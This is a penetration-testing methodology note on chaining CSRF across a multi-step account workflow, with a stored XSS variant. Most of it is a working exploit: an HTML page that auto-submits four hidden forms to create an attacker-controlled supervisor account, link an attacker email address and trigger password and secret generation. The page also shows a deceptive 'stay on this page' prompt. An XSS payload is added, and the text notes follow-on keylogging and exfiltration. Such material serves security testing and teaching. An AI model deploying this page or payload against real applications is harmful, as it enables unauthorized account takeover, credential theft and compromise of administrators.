# CSRF Chain — Multi-Step Account Creation and Stored XSS

When application lacks CSRF protections across sequence of related POST endpoints, individual low-impact actions can be chained into high-impact attack. Multiple CSRF forms submitted simultaneously from single malicious page — each targeting separate step in business workflow — can create accounts, assign credentials, and gain unauthorized application access in single victim visit.

## Indicators

- Multiple state-changing POST endpoints share same base path and accept `action` parameter to select operation
- None of endpoints include hidden CSRF token field
- Session cookies lack `SameSite` attributes
- No `Origin` or `Referer` header validation on POST endpoints
- Multi-step workflow (create entity → assign contact → generate credentials) completable via sequential form submissions

## Exploitation Methodology

1. Map all POST endpoints for target workflow. Identify sequence: entity creation → email/contact association → credential generation.
2. For each endpoint, capture request in Caido and verify absence of any CSRF token.
3. Confirm cookies lack `SameSite` restrictions by inspecting `Set-Cookie` response headers.
4. Build multi-form CSRF page where each form targets different step and submits to hidden iframe.
5. Use `window.onload` to fire all forms simultaneously, and `window.onbeforeunload` to prompt victim to stay.
6. For stored XSS variant, replace text input value with XSS payload.

## Multi-Step CSRF Chain (4 forms, 4 hidden iframes)

```html
<!DOCTYPE html>
<html>
<head>
<script>
window.onload = function() {
    document.getElementById("csrfForm1").submit();
    document.getElementById("csrfForm2").submit();
    document.getElementById("csrfForm3").submit();
    document.getElementById("csrfForm4").submit();
}
window.onbeforeunload = function() {
    return "Please click 'Stay on this page' to allow it to finish loading.";
}
</script>
</head>
<body>

<!-- Step 1: Create a new entity with an attacker-chosen login name -->
<form id="csrfForm1" action="https://target.example.com/app/emailFunction.form?action=addairlinedetails" method="POST" target="f1">
    <input type="hidden" name="txtAirline" value="SY" />
    <input type="hidden" name="txtLoginName" value="attacker" />
    <input type="hidden" name="selUsrType" value="supervisor" />
</form>

<!-- Step 2: Associate attacker's email address with the new entity -->
<form id="csrfForm2" action="https://target.example.com/app/emailFunction.form?action=addemaildetails" method="POST" target="f2">
    <input type="hidden" name="login" value="attacker" />
    <input type="hidden" name="airline" value="SY" />
    <input type="hidden" name="txtEmailAddr" value="attacker@attacker.example.com" />
    <input type="hidden" name="selNotify" value="1" />
</form>

<!-- Step 3: Trigger credential (password) generation -->
<form id="csrfForm3" action="https://target.example.com/app/emailFunction.form" target="f3">
    <input type="hidden" name="action" value="genPwd" />
    <input type="hidden" name="airline" value="SY" />
    <input type="hidden" name="login" value="attacker" />
</form>

<!-- Step 4: Trigger secret/token generation -->
<form id="csrfForm4" action="https://target.example.com/app/emailFunction.form" target="f4">
    <input type="hidden" name="action" value="genSecret" />
    <input type="hidden" name="airline" value="SY" />
    <input type="hidden" name="login" value="attacker" />
</form>

<!-- Hidden iframes absorb each form submission to prevent page navigation -->
<iframe style="display:none" name="f1"></iframe>
<iframe style="display:none" name="f2"></iframe>
<iframe style="display:none" name="f3"></iframe>
<iframe style="display:none" name="f4"></iframe>

</body>
</html>
```

### CSRF to Stored XSS Variant

Replace email address in Step 2 with XSS payload:

```html
<input type="hidden" name="txtEmailAddr"
    value="x&lt;script&gt;alert(document.domain)&lt;/script&gt;@test.example.com" />
```

Payload fires when any admin views entity's contact configuration page. Even with `HttpOnly` cookies, XSS enables: keylogging within admin interface, automated CSRF actions from admin's browser context (which satisfies Referer checks), DOM-based data exfiltration.

## Key Takeaways

- Multi-step workflows where each step lacks CSRF protection compound severity — full chain enabling account creation and credential theft is P2.
- Multi-iframe technique allows firing multiple CSRF forms simultaneously without navigating away.
- `window.onbeforeunload` increases window for form submissions to complete.
- Stored XSS chained through CSRF allows attacker to inject persistent payloads without direct application access.
- When stored XSS lands in admin-visible context, even `HttpOnly` cookies do not fully neutralize impact.
